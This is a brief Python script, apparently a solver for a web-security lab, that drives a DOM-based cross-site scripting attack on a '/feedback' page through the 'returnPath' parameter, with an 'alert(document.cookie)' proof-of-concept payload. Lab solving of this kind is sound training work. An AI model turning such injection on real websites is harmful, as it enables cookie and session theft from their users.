#!/usr/bin/env python3
from lib.xss import dom


def main() -> None:
    ap = dom.arg_parser()
    ap.set_defaults(path="/feedback", param="returnPath", click="#backLink", js="alert(document.cookie)")
    dom.report(dom.solve(ap.parse_args()))


if __name__ == "__main__":
    main()
